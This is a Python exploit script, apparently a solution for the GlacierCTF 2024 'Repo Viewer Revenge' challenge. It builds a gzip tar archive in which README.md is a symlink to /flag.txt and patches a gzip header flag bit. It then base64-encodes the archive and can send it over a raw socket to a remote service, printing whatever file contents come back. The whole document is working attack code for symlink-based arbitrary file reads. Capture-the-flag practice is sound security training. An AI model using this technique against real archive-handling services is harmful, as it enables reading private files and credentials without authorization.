#!/usr/bin/env python3

import argparse
import base64
import os
import socket
import tarfile
import tempfile
from pathlib import Path


def build_exploit_archive(out_path: Path) -> None:
    """
    Create a tar.gz where README.md is a symlink to /flag.txt,
    then patch the gzip header to set the "encrypted" bit.
    """
    out_path = out_path.resolve()

    with tempfile.TemporaryDirectory() as tmpdir:
        tmpdir_path = Path(tmpdir)
        readme_path = tmpdir_path / "README.md"

        # Create a symlink README.md -> /flag.txt inside the temp dir
        try:
            if readme_path.exists() or readme_path.is_symlink():
                readme_path.unlink()
        except FileNotFoundError:
            pass

        os.symlink("/flag.txt", readme_path)

        # Create a normal gzip-compressed tar archive containing README.md
        gz_path = tmpdir_path / "exploit.tar.gz"
        with tarfile.open(gz_path, "w:gz") as tf:
            tf.add(readme_path, arcname="README.md")

        data = bytearray(gz_path.read_bytes())

        # Gzip header layout (simplified):
        # 0: ID1, 1: ID2, 2: CM, 3: FLG
        # We set bit 0x20 in FLG to mark it as "encrypted".
        if len(data) < 4:
            raise ValueError("Gzip file too short to patch header.")

        data[3] |= 0x20

        out_path.write_bytes(data)


def make_payload_bytes(archive_path: Path) -> bytes:
    raw = archive_path.read_bytes()
    b64 = base64.b64encode(raw).decode()
    # Service expects base64, newline, then '@' on its own line
    return (b64 + "\n@\n").encode()


def send_payload(host: str, port: int, payload: bytes) -> None:
    with socket.create_connection((host, port)) as s:
        s.sendall(payload)
        # Print everything the server sends back (likely the flag)
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            print(chunk.decode(errors="replace"), end="")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Exploit script for GlacierCTF 2024 - Repo Viewer Revenge"
    )
    parser.add_argument(
        "-o",
        "--output",
        type=Path,
        default=Path("exploit_patched.tar.gz"),
        help="Path to write the patched archive (default: exploit_patched.tar.gz)",
    )
    parser.add_argument(
        "--host",
        help="Optional remote host to send the payload to (e.g. challs.glacierctf.com)",
    )
    parser.add_argument(
        "--port",
        type=int,
        help="Optional remote port to send the payload to (e.g. 13379)",
    )

    args = parser.parse_args()

    print(f"[+] Building exploit archive at {args.output}")
    build_exploit_archive(args.output)

    payload = make_payload_bytes(args.output)

    if args.host and args.port:
        print(f"[+] Sending payload to {args.host}:{args.port}")
        send_payload(args.host, args.port, payload)
    else:
        print("[+] Payload ready. Send this to the service:")
        print(payload.decode(), end="")


if __name__ == "__main__":
    main()

